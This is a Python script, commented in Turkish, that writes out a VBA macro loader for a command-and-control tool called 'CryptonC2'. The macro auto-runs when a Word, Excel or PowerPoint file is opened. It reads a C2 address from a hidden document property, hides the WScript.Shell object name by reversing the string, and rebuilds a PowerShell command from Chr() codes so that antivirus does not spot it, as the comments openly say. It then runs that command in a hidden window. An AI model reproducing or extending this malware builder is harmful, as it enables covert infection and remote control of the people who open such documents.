# -*- coding: utf-8 -*-
"""macro_vba.bas'i Chr kodlu versiyonla yeniden yazar (AV dostu)."""
codes = open("codes.txt").read().strip()

vba = r'''Attribute VB_Name = "CryptonMod"
Option Explicit

' =====================================================
'  CryptonC2 - Makro Yukleyici (Word / Excel / PowerPoint)
'  Ozellik: C2 adresi dokumanin "CryptonC2" ozel ozelliginden
'  okunur; PowerShell komutu kaynakta METIN olarak yer almaz,
'  calisma aninda Chr() kodlarindan cozulur (AV dostu).
' =====================================================

Private ranFlag As Boolean

Private Function GetC2() As String
    On Error Resume Next
    Dim v As Variant
    v = ""
    v = ActiveDocument.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ThisWorkbook.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ActivePresentation.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    GetC2 = CStr(v)
End Function

Public Sub AutoOpen()
    CryptonRun
End Sub

Public Sub Workbook_Open()
    CryptonRun
End Sub

Public Sub Auto_Open()
    CryptonRun
End Sub

Public Sub OnSlideShowPageChange(ByVal Wn As Long)
    CryptonRun
End Sub

Public Sub CryptonRun()
    If ranFlag Then Exit Sub
    ranFlag = True
    On Error Resume Next
    Dim u As String
    u = GetC2()
    If Len(u) = 0 Then Exit Sub
    Dim sh As Object
    Set sh = CreateObject(StrReverse("llehS.tpircW"))
    sh.Run BuildCmd(u), 0, False
End Sub

Private Function BuildCmd(u As String) As String
    Dim codes As Variant
    codes = Array(%CODES%)
    Dim i As Long, s As String
    s = ""
    For i = LBound(codes) To UBound(codes)
        s = s & Chr(codes(i))
    Next i
    BuildCmd = Replace(s, "%U%", u)
End Function
'''
codes_list = [c.strip() for c in codes.split(",")]
chunks = []
for i in range(0, len(codes_list), 20):
    chunks.append(",".join(codes_list[i:i + 20]))
codes_wrapped = ", _\n         ".join(chunks)

vba = vba.replace("%CODES%", codes_wrapped)
open("macro_vba.bas", "w", encoding="utf-8", newline="\r\n").write(vba)
print("macro_vba.bas yazildi -", len(codes_list), "kod,", len(chunks),
      "satira bolundu")
